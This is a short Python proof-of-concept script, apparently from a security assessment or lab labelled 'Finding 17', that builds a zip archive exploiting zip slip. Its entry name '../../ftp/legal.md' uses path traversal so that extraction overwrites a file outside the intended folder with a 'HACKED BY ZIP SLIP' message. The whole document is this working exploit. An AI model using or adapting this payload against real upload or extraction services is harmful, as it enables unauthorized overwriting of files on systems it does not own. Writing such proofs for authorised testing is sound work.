import zipfile

with zipfile.ZipFile("zip_slip.zip", "w") as zf:
    zf.writestr("../../ftp/legal.md", "HACKED BY ZIP SLIP - Finding 17 - Preuve d ecriture de fichier arbitraire")

print("Zip cree : zip_slip.zip avec l entree '../../ftp/legal.md'")